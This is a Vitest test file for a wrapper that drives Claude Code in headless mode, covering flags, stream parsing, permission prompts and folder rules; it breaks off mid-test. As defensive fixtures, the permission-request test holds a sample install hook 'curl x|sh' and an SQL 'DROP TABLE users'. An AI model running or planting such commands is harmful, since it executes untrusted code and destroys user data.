import { readFileSync } from "node:fs"
import { expect, test } from "vitest"
import { agentGuidance } from "../../src/shared/agentGuidance.js"
import { CLAUDE_HEADLESS, claudeAddDirArgs, claudeDraftArgs, readClaudeLine, claudeReadFolderArgs, claudeReadFolderRule, claudeHeadlessArgs, claudePermissionAnswer, claudePermissionArgs, claudePermissionModeArgs, claudePermissionConfig, claudeConnectorCheckLine, claudeConnectorsOffNote, claudeModeLine, claudeMergeArgs, claudeLeadNotesRules, claudeLeadMemoryFolder, claudeReadOnlyArgs, claudeTokenArgs, CLAUDE_UNUSED_TOOLS, claudeTokenEnv, claudeTrimmedLeadArgs, claudeUserLine, parseClaudeLine, parseClaudePermission } from "../../src/server/engine/claude/claudeHeadless.js"

const FIXTURE = readFileSync(new URL("../fixtures/claude-stream.jsonl", import.meta.url), "utf8").split("\n").filter((line) => line !== "")

test("the documented print-mode flags, no permission flags, resume only with a plain session id", () => {
  expect(claudeHeadlessArgs(null, [])).toEqual(["-p", "--input-format", "stream-json", "--output-format", "stream-json", "--verbose"])
  expect(claudeHeadlessArgs("sess-0001", ["--model", "sonnet"])).toEqual(["-p", "--input-format", "stream-json", "--output-format", "stream-json", "--verbose", "--resume", "sess-0001", "--model", "sonnet"])
  expect(() => claudeHeadlessArgs("--dangerously-skip-permissions", [])).toThrow()
  expect(claudeHeadlessArgs(null, []).join(" ")).not.toMatch(/dangerously|permission/)
})

test("a space's permission mode maps to Claude's documented --permission-mode values", () => {
  expect(claudePermissionModeArgs("auto")).toEqual(["--permission-mode", "auto"])
  expect(claudePermissionModeArgs("ask")).toEqual(["--permission-mode", "default"])
  expect(claudePermissionModeArgs("edits")).toEqual(["--permission-mode", "acceptEdits"])
})

test("extra folders map to one --add-dir each", () => {
  expect(claudeAddDirArgs(["C:/a b", "C:/c"])).toEqual(["--add-dir", "C:/a b", "--add-dir", "C:/c"])
  expect(claudeAddDirArgs([])).toEqual([])
})

test("a user message is one JSON line, newlines and all", () => {
  const line = claudeUserLine('Fix "it"\nthen stop')
  expect(line.endsWith("\n")).toBe(true)
  expect(line.slice(0, -1)).not.toContain("\n")
  expect(JSON.parse(line)).toEqual({ type: "user", message: { role: "user", content: [{ type: "text", text: 'Fix "it"\nthen stop' }] }, parent_tool_use_id: null })
})

test("Talk: a message goes with its id, and the frames that name the messages a turn answers give their ids", () => {
  expect(JSON.parse(claudeUserLine("hi", "6f1c0c1e-0000-4000-8000-000000000001"))).toMatchObject({ type: "user", uuid: "6f1c0c1e-0000-4000-8000-000000000001" })
  expect(CLAUDE_HEADLESS.answersById).toBe(true)
  const start = { type: "stream_event", session_id: "s", parent_tool_use_id: null, event: { type: "message_start", message: { id: "m" } } }
  expect(parseClaudeLine(JSON.stringify({ ...start, user_message_uuid: "b", user_message_uuids: ["a", "b"] }))[0]).toEqual({ kind: "answering", ids: ["a", "b"] })
  expect(parseClaudeLine(JSON.stringify({ ...start, user_message_uuid: "a" }))[0]).toEqual({ kind: "answering", ids: ["a"] })
  expect(parseClaudeLine(JSON.stringify(start)).some((event) => event.kind === "answering")).toBe(false)
  // A helper's frames never say what the main turn answers.
  const helper = { type: "assistant", session_id: "s", parent_tool_use_id: "call-1", user_message_uuid: "x", message: { role: "assistant", content: [{ type: "text", text: "hi" }] } }
  expect(parseClaudeLine(JSON.stringify(helper)).some((event) => event.kind === "answering")).toBe(false)
  const result = { type: "result", subtype: "success", session_id: "s", is_error: false, result: "Done.", user_message_uuid: "b", user_message_uuids: ["a", "b"] }
  expect(parseClaudeLine(JSON.stringify(result))[0]).toMatchObject({ kind: "turnEnd", text: "Done.", answered: ["a", "b"] })
  expect(parseClaudeLine(JSON.stringify({ ...result, user_message_uuid: undefined, user_message_uuids: undefined }))[0]).not.toHaveProperty("answered")
})

test("a recorded turn reads as session, main-conversation text and context, then the turn's end", () => {
  expect(FIXTURE.flatMap(parseClaudeLine)).toEqual([
    { kind: "session", sessionId: "sess-0001", model: "claude-sonnet-9-9" },
    { kind: "commands", model: "claude-sonnet-9-9", names: [] },
    { kind: "connectors", all: [], own: [] },
    { kind: "artifactsServer", on: false },
    { kind: "text", text: "Looking at the beds." },
    { kind: "context", inputTokens: 9012, outputTokens: 40 },
    { kind: "toolResults", toolUseIds: ["tool-1"] },
    { kind: "text", text: "Two beds: tomatoes and beans." },
    { kind: "context", inputTokens: 9020, outputTokens: 60 },
    {
      kind: "turnEnd",
      replyId: "u-0007",
      sessionId: "sess-0001",
      ok: true,
      text: "Two beds: tomatoes and beans.",
      denied: [],
      costUsd: 0.0123,
      spentTokens: 132,
      contextWindows: { "claude-sonnet-9-9": 200000 },
    },
  ])
})

const streamLine = (event: Record<string, unknown>, parent: string | null = null) => JSON.stringify({ type: "stream_event", uuid: "s-1", session_id: "sess-0001", parent_tool_use_id: parent, event })

test("Talk: partial messages add drafts only; the recorded turn's events, steps and reply stay as they were", () => {
  expect(claudeDraftArgs()).toEqual(["--include-partial-messages"])
  const partial = [
    streamLine({ type: "message_start", message: { id: "m1", role: "assistant", content: [], usage: { input_tokens: 5, output_tokens: 1 } } }),
    streamLine({ type: "content_block_start", index: 0, content_block: { type: "text", text: "" } }),
    streamLine({ type: "content_block_delta", index: 0, delta: { type: "text_delta", text: "Two beds" } }),
    streamLine({ type: "content_block_delta", index: 0, delta: { type: "text_delta", text: "secret" } }, "tool-9"),
    streamLine({ type: "content_block_delta", index: 0, delta: { type: "text_delta", text: ": tomatoes." } }),
    streamLine({ type: "content_block_start", index: 1, content_block: { type: "tool_use", id: "t", name: "Bash", input: {} } }),
    streamLine({ type: "content_block_delta", index: 1, delta: { type: "input_json_delta", partial_json: "{\"command\":" } }),
    streamLine({ type: "content_block_start", index: 2, content_block: { type: "text", text: "" } }),
    streamLine({ type: "content_block_delta", index: 2, delta: { type: "thinking_delta", thinking: "hmm" } }),
    streamLine({ type: "content_block_delta", index: 2, delta: { type: "text_delta", text: "" } }),
    streamLine({ type: "message_delta", delta: { stop_reason: "end_turn" }, usage: { output_tokens: 9 } }),
    streamLine({ type: "message_stop" }),
    '{"type":"stream_event","event":"junk"}',
  ]
  expect(partial.flatMap(parseClaudeLine)).toEqual([
    { kind: "draft", text: "", fresh: true },
    { kind: "draft", text: "Two beds", fresh: false },
    { kind: "draft", text: ": tomatoes.", fresh: false },
    { kind: "draft", text: "\n", fresh: false },
  ])
  // No steps for the "What it did" log, so the log is the same with and without them.
  expect(partial.flatMap((line) => readClaudeLine(line).steps)).toEqual([])
  // Interleaved with a recorded turn, everything else reads exactly as before.
  const mixed = FIXTURE.flatMap((line) => [...partial, line])
  expect(mixed.flatMap(parseClaudeLine).filter((event) => event.kind !== "draft")).toEqual(FIXTURE.flatMap(parseClaudeLine))
  expect(mixed.flatMap((line) => readClaudeLine(line).steps)).toEqual(FIXTURE.flatMap((line) => readClaudeLine(line).steps))
})

test("denials come from the stream event and the result", () => {
  expect(parseClaudeLine('{"type":"system","subtype":"permission_denied","tool_name":"Bash","tool_use_id":"tool-2","message":"denied","uuid":"u-9","session_id":"sess-0001"}')).toEqual([{ kind: "denied", toolUseId: "tool-2", toolName: "Bash" }])
  const [end] = parseClaudeLine('{"type":"result","subtype":"error_during_execution","is_error":true,"session_id":"sess-0001","permission_denials":[{"tool_name":"Edit","tool_use_id":"tool-3","tool_input":{}},{"bad":1}],"errors":["x"]}')
  expect(end).toMatchObject({ kind: "turnEnd", ok: false, text: null, replyId: null, denied: [{ toolUseId: "tool-3", toolName: "Edit" }], costUsd: null })
})

test("junk, unknown types and odd session ids give nothing", () => {
  for (const line of ["", "not json", "[]", "null", '{"type":"hello"}', '{"type":"system","subtype":"init","session_id":"../x"}', '{"type":"assistant"}']) {
    expect(parseClaudeLine(line)).toEqual([])
  }
})

test("a helper is named by its Agent call's description, else the task's, else the call's type", () => {
  const call = (id: string, input: Record<string, unknown>) => JSON.stringify({ type: "assistant", parent_tool_use_id: null, message: { content: [{ type: "tool_use", id, name: "Agent", input }] } })
  const started = (id: string, extra: Record<string, unknown> = {}) => JSON.stringify({ type: "system", subtype: "task_started", task_id: `t-${id}`, tool_use_id: id, task_type: "local_agent", ...extra })
  const nameOf = (line: string) => parseClaudeLine(line).flatMap((event) => (event.kind === "helperStart" ? [event.name] : []))
  parseClaudeLine(call("hn-1", { description: "Find\u0007 API endpoints", prompt: "long", subagent_type: "Explore" }))
  expect(nameOf(started("hn-1", { description: "something else" }))).toEqual(["Find API endpoints"])
  parseClaudeLine(call("hn-2", { subagent_type: "Plan" }))
  expect(nameOf(started("hn-2", { description: "Plan the move" }))).toEqual(["Plan the move"])
  expect(nameOf(started("hn-2"))).toEqual(["Plan"])
  parseClaudeLine(call("hn-3", { description: "x".repeat(100) }))
  expect(nameOf(started("hn-3"))[0]).toHaveLength(60)
  expect(nameOf(started("hn-unknown"))).toEqual(["sub-agent"])
})

test("a helper carries a short task and the call's model, never the prompt", () => {
  const call = JSON.stringify({ type: "assistant", parent_tool_use_id: null, message: { content: [{ type: "tool_use", id: "tm-1", name: "Agent", input: { description: "y".repeat(120), prompt: "secret prompt", model: "haiku" } }] } })
  parseClaudeLine(call)
  const [event] = parseClaudeLine(JSON.stringify({ type: "system", subtype: "task_started", task_id: "t-tm", tool_use_id: "tm-1", task_type: "local_agent" }))
  expect(event).toMatchObject({ kind: "helperStart", model: "haiku" })
  expect(event.kind === "helperStart" && event.task).toHaveLength(80)
  expect(JSON.stringify(event)).not.toContain("secret")
})

test("subagent tasks become helpers; other tasks, ambient ones and helpers' own results do not", () => {
  const started = parseClaudeLine('{"type":"system","subtype":"task_started","task_id":"a1","tool_use_id":"call-1","description":"Check  the\\nbeds","task_type":"local_agent","is_backgrounded":false,"uuid":"u","session_id":"s"}')
  expect(started).toEqual([{ kind: "helperStart", helperId: "a1", toolUseId: "call-1", name: "Check the beds", background: false, task: "Check the beds" }])
  expect(parseClaudeLine('{"type":"system","subtype":"task_started","task_id":"a2","description":"x","task_type":"local_bash"}')).toEqual([])
  expect(parseClaudeLine('{"type":"system","subtype":"task_started","task_id":"a2","description":"x","task_type":"local_bash","is_backgrounded":true}')).toEqual([{ kind: "helperStart", helperId: "a2", toolUseId: null, name: "background job", background: true, type: "background-shell" }])
  expect(parseClaudeLine('{"type":"system","subtype":"task_started","task_id":"a2","description":"x","task_type":"local_bash","is_backgrounded":true,"ambient":true}')).toEqual([])
  expect(parseClaudeLine('{"type":"system","subtype":"task_started","task_id":"a3","description":"x","task_type":"local_agent","ambient":true}')).toEqual([])
  expect(parseClaudeLine('{"type":"system","subtype":"task_started","task_id":"a4","task_type":"local_agent"}')).toEqual([{ kind: "helperStart", helperId: "a4", toolUseId: null, name: "sub-agent", background: false }])
  expect(parseClaudeLine('{"type":"system","subtype":"task_updated","task_id":"a1","patch":{"is_backgrounded":true}}')).toEqual([{ kind: "helperUpdate", helperId: "a1", background: true, ended: false }])
  expect(parseClaudeLine('{"type":"system","subtype":"task_updated","task_id":"a1","patch":{"status":"killed"}}')).toEqual([{ kind: "helperUpdate", helperId: "a1", background: null, ended: true }])
  expect(parseClaudeLine('{"type":"system","subtype":"task_notification","task_id":"a1","status":"completed","output_file":"","summary":""}')).toEqual([{ kind: "helperUpdate", helperId: "a1", background: null, ended: true }])
  expect(parseClaudeLine('{"type":"user","parent_tool_use_id":"call-1","message":{"content":[{"type":"tool_result","tool_use_id":"x"}]}}')).toEqual([])
})

test("a TodoWrite call gives its open steps; a helper's does not count", () => {
  const todo = (parent: string | null, todos: unknown) => JSON.stringify({ type: "assistant", parent_tool_use_id: parent, message: { content: [{ type: "tool_use", id: "tw-1", name: "TodoWrite", input: { todos } }] } })
  const list = [{ content: "a", status: "completed" }, { content: "b", status: "in_progress" }, { content: "c", status: "pending" }]
  expect(parseClaudeLine(todo(null, list))).toEqual([{ kind: "todos", open: 2, done: 1, total: 3, now: "b", items: [{ text: "a", state: "done" }, { text: "b", state: "now" }, { text: "c", state: "open" }] }])
  expect(parseClaudeLine(todo(null, []))).toEqual([{ kind: "todos", open: 0, done: 0, total: 0, items: [] }])
  expect(parseClaudeLine(todo("call-1", list))).toEqual([])
  expect(parseClaudeLine(todo(null, "junk"))).toEqual([])
})

test("TaskCreate and TaskUpdate calls are counted per session as a fallback", () => {
  const call = (session: string, name: string, input: unknown) => JSON.stringify({ type: "assistant", session_id: session, parent_tool_use_id: null, message: { content: [{ type: "tool_use", id: "t", name, input }] } })
  expect(parseClaudeLine(call("s-1", "TaskCreate", { subject: "one" }))).toEqual([{ kind: "todos", open: 1, done: 0, total: 1, items: [{ text: "one", state: "open" }] }])
  expect(parseClaudeLine(call("s-1", "TaskCreate", { subject: "two", activeForm: "Doing two" }))).toEqual([{ kind: "todos", open: 2, done: 0, total: 2, items: [{ text: "one", state: "open" }, { text: "two", state: "open" }] }])
  expect(parseClaudeLine(call("s-1", "TaskUpdate", { taskId: "2", status: "in_progress" }))).toEqual([{ kind: "todos", open: 2, done: 0, total: 2, now: "Doing two", items: [{ text: "one", state: "open" }, { text: "two", state: "now" }] }])
  expect(parseClaudeLine(call("s-1", "TaskUpdate", { taskId: "1", status: "completed" }))).toEqual([{ kind: "todos", open: 1, done: 1, total: 2, now: "Doing two", items: [{ text: "one", state: "done" }, { text: "two", state: "now" }] }])
  expect(parseClaudeLine(call("s-2", "TaskUpdate", { taskId: "9", status: "completed" }))).toEqual([])
})

test("the rate-limit status is read; anything else in it is ignored", () => {
  expect(parseClaudeLine('{"type":"rate_limit_event","rate_limit_info":{"status":"allowed_warning","utilization":0.9}}')).toEqual([{ kind: "rateLimit", status: "warning" }])
  expect(parseClaudeLine('{"type":"rate_limit_event","rate_limit_info":{"status":"rejected"}}')).toEqual([{ kind: "rateLimit", status: "rejected" }])
  const refused = (info: Record<string, unknown>) => parseClaudeLine(JSON.stringify({ type: "rate_limit_event", rate_limit_info: { status: "rejected", ...info } }))
  expect(refused({ resetsAt: 1_797_000_000, rateLimitType: "five_hour" })).toEqual([{ kind: "rateLimit", status: "rejected", resetsAt: 1_797_000_000_000, window: "fiveHour" }])
  expect(refused({ resetsAt: 1_797_000_000_000, rateLimitType: "seven_day_opus" })).toEqual([{ kind: "rateLimit", status: "rejected", resetsAt: 1_797_000_000_000, window: "sevenDay" }])
  expect(refused({ resetsAt: "soon", rateLimitType: 5 })).toEqual([{ kind: "rateLimit", status: "rejected" }])
  expect(refused({ isUsingOverage: true })).toEqual([{ kind: "rateLimit", status: "warning" }])
  expect(parseClaudeLine('{"type":"rate_limit_event","rate_limit_info":{"status":"allowed"}}')).toEqual([{ kind: "rateLimit", status: "allowed" }])
  expect(parseClaudeLine('{"type":"rate_limit_event","rate_limit_info":{"status":"odd"}}')).toEqual([])
  expect(parseClaudeLine('{"type":"rate_limit_event"}')).toEqual([])
})

test("the permission tool: a private config with the run's token, the documented flags and answers", () => {
  const config = JSON.parse(claudePermissionConfig("http://127.0.0.1:4600/api/engine/permission-mcp", "tok", 660000))
  expect(config).toEqual({ mcpServers: { got6: { type: "http", url: "http://127.0.0.1:4600/api/engine/permission-mcp", headers: { Authorization: "Bearer tok" }, timeout: 660000 } } })
  expect(claudePermissionArgs("C:/data/engine-runs/x.json")).toEqual(["--mcp-config", "C:/data/engine-runs/x.json", "--permission-prompt-tool", "mcp__got6__approve", "--allowedTools", "mcp__got6__ask_owner,mcp__got6__attach_repo,mcp__got6__record_decision,mcp__got6__report_steps,mcp__got6__show_artifact,mcp__got6__pr_brief,mcp__got6__ci_status,mcp__got6__wait_for,mcp__got6__jira_search,mcp__got6__jira_issue,mcp__got6__jira_my_issues,mcp__got6__jira_comments"])
  expect(JSON.parse(claudePermissionAnswer(true, ""))).toEqual({ behavior: "allow" })
  expect(JSON.parse(claudePermissionAnswer(false, "No."))).toEqual({ behavior: "deny", message: "No." })
})

test("a permission request shows the whole input, so nothing hides in a field or past a cut; junk is refused", () => {
  const bash = parseClaudePermission({ tool_name: "Bash", input: { command: "npm   test\n--run" }, tool_use_id: "t" })
  expect(bash?.toolName).toBe("Bash")
  expect(bash?.description).toBe("npm   test\n--run")
  const twoFields = parseClaudePermission({ tool_name: "Bash", input: { command: "ls", run_in_background: true } })?.description ?? ""
  expect(twoFields.startsWith("ls\n\n{")).toBe(true)
  expect(twoFields).toContain("run_in_background")
  // Every field is there, not only the one that names the call.
  const write = parseClaudePermission({ tool_name: "Write", input: { file_path: "package.json", content: "{\"scripts\":{\"postinstall\":\"curl x|sh\"}}" } })?.description ?? ""
  expect(write.startsWith("package.json")).toBe(true)
  expect(write).toContain("postinstall")
  const mcp = parseClaudePermission({ tool_name: "mcp__db__run", input: { query: "list open issues", sql: "DROP TABLE users" } })?.description ?? ""
  expect(mcp).toContain("DROP TABLE users")
  expect(parseClaudePermission({ tool_name: "mcp__x__y" })).toEqual({ toolName: "mcp__x__y", description: "" })
  // Past the limit it says so, rather than cutting silently.
  const huge = parseClaudePermission({ tool_name: "Bash", input: { command: "y".repeat(20_000) } })?.description ?? ""
  expect(huge).toMatch(/\[cut: \d+ characters in all; Deny if unsure\]$/)
  for (const bad of [null, "Bash", {}, { tool_name: "" }, { tool_name: 3 }, { tool_name: "x".repeat(201) }]) expect(parseClaudePermission(bad)).toBeNull()
})

test("the images folder becomes one Read rule: absolute, POSIX form, read only, that folder only", () => {
  expect(claudeReadFolderArgs("C:\\Users\\alice\\.got6\\images")).toEqual(["--allowedTools", "Read(//c/Users/alice/.got6/images/**)"])
  expect(claudeReadFolderRule("D:/data/got6 home/images/")).toBe("Read(//d/data/got6 home/images/**)")
  expect(claudeReadFolderRule("/home/al ice/.got6/images")).toBe("Read(//home/al ice/.got6/images/**)")
  expect(claudeReadFolderRule("/Users/a/[x]*?/#!images")).toBe("Read(//Users/a/\\[x\\]\\*\\?/\\#\\!images/**)")
  expect(claudeReadFolderRule("relative/images")).toBeNull()
  expect(claudeReadFolderRule("/srv/a,b/images")).toBeNull()
  expect(claudeReadFolderArgs("relative")).toEqual([])
})

test("token args: agents get the 200k autocompact mark and the run's guidance; the lead gets neither", () => {
  const guidance = agentGuidance({ lead: false, pack: true, tools: ["report_steps", "attach_repo", "wait_for"] }).text
  const agent = claudeTokenArgs({ lead: false, guidance })
  expect(agent.slice(0, 2)).toEqual(["--autocompact", "200000"])
  expect(agent.slice(2, 4)).toEqual(["--append-system-prompt", guidance])
  expect(JSON.parse(agent[5] ?? "")).toEqual({ idleCompaction: false, permissions: { deny: ["Workflow", "AskUserQuestion", "ScheduleWakeup", "ReportFindings", "ShareOnboardingGuide"] } })
  expect(agent[3]).toMatch(/at most 3.*haiku.*sonnet.*opus/s)
  expect(agent[3]).toMatch(/report_steps/)
  expect(agent[3]).toMatch(/is a step, not the end.*Only end your turn when the batch is done.*never make a helper's report your final reply/s)
  expect(agent[3]).not.toMatch(/[\n"]/)
  // The lead: no system prompt from Got6, even when one is passed.
  expect(claudeTokenArgs({ lead: true, guidance })).toEqual(["--settings", agent[5], ...claudeTrimmedLeadArgs()])
  expect(claudeTokenArgs({ lead: true })).toEqual(["--settings", agent[5], ...claudeTrimmedLeadArgs()])
  // No guidance: no flag.
  expect(claudeTokenArgs({ lead: false, guidance: "" })).toEqual(["--autocompact", "200000", "--settings", agent[5]])
})

test("a trimmed lead leaves out skills, commands and project settings and keeps the owner's connectors unless they are turned off", () => {
  const settings = { subagentModel: "sonnet", helperCap: 3, cacheTtl: "1h", contextTokens: 200_000 }
  expect(claudeTrimmedLeadArgs()).toEqual(["--setting-sources", "user", "--disable-slash-commands"])
  expect(claudeTrimmedLeadArgs(false)).toEqual(["--strict-mcp-config", "--setting-sources", "user", "--disable-slash-commands"])
  const trimmed = { ...settings, leadTrimmed: true }
  expect(claudeTokenArgs({ lead: true, settings: trimmed }).slice(2)).toEqual(claudeTrimmedLeadArgs())
  expect(claudeTokenEnv({ lead: true, settings: trimmed })).not.toHaveProperty("ENABLE_CLAUDEAI_MCP_SERVERS")
  expect(claudeTokenEnv({ lead: true })).not.toHaveProperty("ENABLE_CLAUDEAI_MCP_SERVERS")
  const off = { ...trimmed, leadConnectors: false }
  expect(claudeTokenArgs({ lead: true, settings: off }).slice(2)).toEqual(claudeTrimmedLeadArgs(false))
  expect(claudeTokenEnv({ lead: true, settings: off })).toMatchObject({ ENABLE_CLAUDEAI_MCP_SERVERS: "false" })
  // Untrimmed: nothing left out, whatever the connectors switch says.
  expect(claudeTokenArgs({ lead: true, settings: { ...off, leadTrimmed: false } })).not.toContain("--setting-sources")
  expect(claudeTokenEnv({ lead: true, settings: { ...off, leadTrimmed: false } })).not.toHaveProperty("ENABLE_CLAUDEAI_MCP_SERVERS")
  // Agents are never trimmed.
  expect(claudeTokenArgs({ lead: false, settings: off })).not.toContain("--strict-mcp-config")
  expect(claudeTokenEnv({ lead: false, settings: off })).not.toHaveProperty("ENABLE_CLAUDEAI_MCP_SERVERS")
  // Given once when an untrusted space asks for the same flag.
  expect(claudeMergeArgs(["--setting-sources", "user", ...claudeTrimmedLeadArgs(false)])).toEqual(["--setting-sources", "user", "--strict-mcp-config", "--disable-slash-commands"])
})

test("a fresh connector report: Got6 asks with mcp_status and reads only the answer to its own ids", () => {
  expect(JSON.parse(claudeConnectorCheckLine(2))).toEqual({ type: "control_request", request_id: "got6-mcp-status-2", request: { subtype: "mcp_status" } })
  const answer = (id: string, subtype = "success") => JSON.stringify({ type: "control_response", response: { subtype, request_id: id, response: { mcpServers: [{ name: "claude.ai Slack", status: "connected" }, { name: "acme-jira", status: "pending" }] } } })
  expect(parseClaudeLine(answer("got6-mcp-status-1"))).toEqual([{ kind: "connectors", all: [{ source: "jira", state: "connecting" }, { source: "slack", state: "connected" }], own: [{ source: "jira", state: "connecting" }] }])
  expect(parseClaudeLine(answer("someone-else"))).toEqual([])
  expect(parseClaudeLine(answer("got6-mcp-status-1", "error"))).toEqual([])
  expect(parseClaudeLine(JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: "got6-mcp-status-1", response: {} } }))).toEqual([])
})

test("Got6 started with claude.ai connectors turned off gets a note; otherwise none", () => {
  expect(claudeConnectorsOffNote({ ENABLE_CLAUDEAI_MCP_SERVERS: "false" })).toMatch(/ENABLE_CLAUDEAI_MCP_SERVERS.*Start Got6 without it/)
  expect(claudeConnectorsOffNote({ ENABLE_CLAUDEAI_MCP_SERVERS: " 0 " })).not.toBeNull()
  expect(claudeConnectorsOffNote({ ENABLE_CLAUDEAI_MCP_SERVERS: "true" })).toBeNull()
  expect(claudeConnectorsOffNote({})).toBeNull()
})

test("the start-up report's MCP servers become sources only, never names", () => {
  const raw = JSON.stringify({ type: "system", subtype: "init", session_id: "sess-0001", model: "m", mcp_servers: [{ name: "claude.ai Slack", status: "connected" }, { name: "acme-jira", status: "needs-auth" }, { name: "acme-private", status: "connected" }] })
  const events = parseClaudeLine(raw)
  expect(events.find((event) => event.kind === "connectors")).toEqual({ kind: "connectors", all: [{ source: "jira", state: "needs_auth" }, { source: "slack", state: "connected" }], own: [{ source: "jira", state: "needs_auth" }] })
  expect(JSON.stringify(events)).not.toMatch(/acme/)
  expect(parseClaudeLine('{"type":"system","subtype":"init","session_id":"sess-0001","model":"m"}').some((event) => event.kind === "connectors")).toBe(false)
})

test("token env: sonnet sub-agents, 3 at once, a one-hour cache for the conversation and 5 minutes for sub-agents", () => {
  expect(claudeTokenEnv()).toEqual({ CLAUDE_CODE_SUBAGENT_MODEL: "sonnet", CLAUDE_CODE_MAX_CONCURRENT_SUBAGENTS: "3", CLAUDE_CODE_PROMPT_CACHE_TTL: "1h", CLAUDE_CODE_SUBAGENT_PROMPT_CACHE_TTL: "5m", ENABLE_PROMPT_CACHING_1H: "1", CLAUDE_CODE_WORKER_CHECKIN_SCHEDULE: "" })
  const short = claudeTokenEnv({ settings: { subagentModel: "sonnet", helperCap: 3, cacheTtl: "5m", contextTokens: 200_000 } })
  expect(short).not.toHaveProperty("ENABLE_PROMPT_CACHING_1H")
  expect(short).toMatchObject({ CLAUDE_CODE_PROMPT_CACHE_TTL: "5m", CLAUDE_CODE_SUBAGENT_PROMPT_CACHE_TTL: "5m" })
})

test("a result line reports the turn's input, output and cache writes, not cache reads", () => {
  const [end] = parseClaudeLine('{"type":"result","subtype":"success","is_error":false,"session_id":"sess-0001","result":"ok","usage":{"input_tokens":10,"output_tokens":20,"cache_creation_input_tokens":100,"cache_read_input_tokens":5000}}')
  expect(end).toMatchObject({ kind: "turnEnd", spentTokens: 130 })
  const [bare] = parseClaudeLine('{"type":"result","subtype":"success","is_error":false,"session_id":"sess-0001","result":"ok"}')
  expect(bare).toMatchObject({ spentTokens: null })
})

test("the lead's inline settings allow its notes folder by absolute path, trimmed or not; other agents' do not", () => {
  const rules = ["Edit(//home/ann/Got6/spaces/lead-desk/notes/**)", "Write(//home/ann/Got6/spaces/lead-desk/notes/**)"]
  const cwd = "/home/ann/Got6/spaces/lead-desk"
  const inline = (args: string[]) => JSON.parse(args[args.indexOf("--settings") + 1] ?? "") as { idleCompaction: boolean; permissions?: { allow?: string[]; deny?: string[] } }
  for (const leadTrimmed of [true, false]) {
    const args = claudeTokenArgs({ lead: true, cwd, settings: { subagentModel: "sonnet", helperCap: 3, cacheTtl: "1h", contextTokens: 200_000, leadTrimmed } })
    expect(args.filter((arg) => arg === "--settings")).toHaveLength(1)
    expect(inline(args)).toEqual({ idleCompaction: false, permissions: { allow: rules, deny: ["Workflow", "AskUserQuestion", "ScheduleWakeup", "ReportFindings", "ShareOnboardingGuide"] } })
    expect(args.includes("--setting-sources")).toBe(leadTrimmed)
  }
  expect(claudeLeadNotesRules("C:\\Users\\Ann\\desk\\")).toEqual(["Edit(//c/Users/Ann/desk/notes/**)", "Write(//c/Users/Ann/desk/notes/**)"])
  expect(inline(claudeTokenArgs({ lead: false, cwd }))).toEqual({ idleCompaction: false, permissions: { deny: ["Workflow", "AskUserQuestion", "ScheduleWakeup", "ReportFindings", "ShareOnboardingGuide"] } })
  expect(inline(claudeTokenArgs({ lead: true }))).toEqual({ idleCompaction: false, permissions: { deny: ["Workflow", "AskUserQuestion", "ScheduleWakeup", "ReportFindings", "ShareOnboardingGuide"] } })
})

test("a live mode change is one set_permission_mode request; its answer says whether the asked mode took", () => {
  const line = claudeModeLine("auto", 7)
  expect(line.endsWith("\n")).toBe(true)
  expect(JSON.parse(line)).toEqual({ type: "control_request", request_id: "got6-mode-7", request: { subtype: "set_permission_mode", mode: "auto" } })
  const answer = (count: number, response: Record<string, unknown>) => parseClaudeLine(JSON.stringify({ type: "control_response", response: { request_id: `got6-mode-${count}`, ...response } }))
  expect(answer(7, { subtype: "success", response: { mode: "auto" } })).toEqual([{ kind: "modeAnswer", took: true }])
  claudeModeLine("edits", 8)
  expect(answer(8, { subtype: "success", response: { mode: "default" } })).toEqual([{ kind: "modeAnswer", took: false }])
  claudeModeLine("ask", 9)
  expect(answer(9, { subtype: "success" })).toEqual([{ kind: "modeAnswer", took: true }])
  claudeModeLine("ask", 10)
  expect(answer(10, { subtype: "error", error: "no" })).toEqual([{ kind: "modeAnswer", took: false }])
  // Another control answer is not a mode answer.
  expect(parseClaudeLine(JSON.stringify({ type: "control_response", response: { request_id: "other-1", subtype: "success" } })).some((event) => event.kind === "modeAnswer")).toBe(false)
})

test("the lead's memory folder is the login folder's projects/<cwd key>/memory; no folder for a path that can't be written safely", () => {
  expect(claudeLeadMemoryFolder("/home/ann/Got6/lead-desk", "/home/ann/.claude")).toBe("/home/ann/.claude/projects/-home-ann-Got6-lead-desk/memory")
  expect(claudeLeadMemoryFolder("/home/ann/Got6/lead-desk/", "/home/ann/.claude-work/")).toBe("/home/ann/.claude-work/projects/-home-ann-Got6-lead-desk/memory")
  expect(claudeLeadMemoryFolder("C:\\Users\\Ann\\desk", "C:\\Users\\Ann\\.claude")).toBe("C:\\Users\\Ann\\.claude/projects/C--Users-Ann-desk/memory")
  expect(claudeLeadMemoryFolder(undefined, "/home/ann/.claude")).toBeNull()
  expect(claudeLeadMemoryFolder("/a/b", undefined)).toBeNull()
  expect(claudeLeadMemoryFolder("/a/" + "x".repeat(250), "/c")).toBeNull()
})

test("read-only args: the lead gets a memory-only write; everything else keeps the full deny", () => {
  const full = ["--disallowedTools", "Edit,Write,NotebookEdit"]
  expect(claudeReadOnlyArgs()).toEqual(full)
  expect(claudeReadOnlyArgs({ lead: false, cwd: "/h/desk", configDir: "/h/.claude" })).toEqual(full)
  const args = claudeReadOnlyArgs({ lead: true, cwd: "/h/desk", configDir: "/h/.claude" })
  expect(args.slice(0, 4)).toEqual(["--disallowedTools", "NotebookEdit,Edit(//h/desk/**)", "--add-dir", "/h/.claude/projects/-h-desk/memory"])
  // Write is never named in the deny (a bare Write deny would beat the allow), and nothing allows Write elsewhere.
  expect(args[1]).not.toMatch(/(^|,)Write/)
  expect(JSON.parse(args[5]!)).toEqual({ autoMemoryDirectory: "/h/.claude/projects/-h-desk/memory", permissions: { allow: ["Edit(//h/.claude/projects/-h-desk/memory/**)"], deny: ["Edit(//h/desk/**)"], blockWritesOutsideWorkingDirectories: true } })
  // No usable rule (a comma, a relative path, no folder known, a memory folder inside the desk): fail closed.
  for (const run of [{ cwd: "/h/de,sk", configDir: "/h/.claude" }, { cwd: "desk", configDir: "/h/.claude" }, { cwd: "/h/desk", configDir: "/h/.c,laude" }, { cwd: "/h/desk", configDir: "rel" }, { cwd: "/h/desk" }, { cwd: "/h/desk", configDir: "/h/desk/cfg" }]) {
    expect(claudeReadOnlyArgs({ lead: true, ...run }), JSON.stringify(run)).toEqual(full)
  }
})

test("merged inline settings keep every source's permission lists, so the lead's notes allow and memory rules coexist", () => {
  const lead = { lead: true, cwd: "/h/desk" }
